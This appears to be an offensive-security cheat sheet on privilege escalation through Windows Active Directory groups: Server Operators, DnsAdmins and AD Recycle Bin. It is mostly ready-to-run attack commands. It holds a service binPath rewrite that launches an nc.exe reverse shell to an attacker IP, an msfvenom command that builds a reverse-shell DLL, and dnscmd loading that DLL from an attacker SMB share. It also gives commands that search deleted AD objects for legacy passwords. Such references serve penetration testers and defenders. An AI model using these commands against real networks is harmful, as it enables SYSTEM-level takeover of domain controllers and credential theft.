# Privileged Group Abuses (Windows / AD)

## Server Operators Abuse

Members can start/stop services and modify service `binPath`.

**Requirement**: Member of `Server Operators` group.

```cmd
whoami /groups | findstr "Server Operators"
net group "Server Operators" /domain
```

Exploit:

```cmd
# Modify binPath to execute reverse shell
sc.exe config VMTools binPath="C:\Users\test\Documents\nc.exe -e cmd <ATTACKER_IP> 443"
sc.exe stop VMTools
sc.exe start VMTools
```

```bash
rlwrap -cAr nc -nlvp 443
```

---

## DNS Admins Abuse

Members can load a custom DLL into the `dns` service, which runs as `SYSTEM` on the Domain Controller.

**Requirement**: Member of `DnsAdmins` group.

```bash
# 1. Generate malicious DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=443 -f dll -o pwn.dll

# 2. Host via SMB
impacket-smbserver smbFolder $(pwd) -smb2support

# 3. Start listener
rlwrap -cAr nc -nlvp 443
```

```cmd
# 4. Configure DNS to load DLL and restart service
dnscmd.exe /config /serverlevelplugindll \\<ATTACKER_IP>\smbFolder\pwn.dll
sc.exe stop dns
sc.exe start dns

# Cleanup
dnscmd dc01 /config /serverlevelplugindll 0
sc.exe stop dns
sc.exe start dns
```

---

## AD Recycle Bin Group

Members can enumerate deleted AD objects, which may contain legacy passwords (`cascadeLegacyPwd`, `description`, `info`) or restorable admin accounts.

**Requirement**: Member of `AD Recycle Bin` group or equivalent rights.

```powershell
# Enumerate deleted users
Get-ADObject -Filter {Deleted -eq $true -and ObjectClass -eq "user"} -IncludeDeletedObjects -Properties * |
  Select-Object Name, Description, cascadeLegacyPwd, sAMAccountName

# Restore a deleted user
Restore-ADObject -Identity "CN=oldadmin\0ADEL:<GUID>,CN=Deleted Objects,DC=corp,DC=local"
```

```bash
# Linux (ldapsearch with LDAP_SHOW_DELETED_OID control)
ldapsearch -x -H ldap://<DC_IP> -D 'john@corp.local' -w 'Password123' \
  -b 'CN=Deleted Objects,DC=corp,DC=local' \
  -E '!1.2.840.113556.1.4.417' \
  "(isDeleted=TRUE)" sAMAccountName description cascadeLegacyPwd

# bloodyAD
bloodyAD -u john -p Password123 -d corp.local --host <DC_IP> \
  get object "CN=Deleted Objects,DC=corp,DC=local" --attr *
```
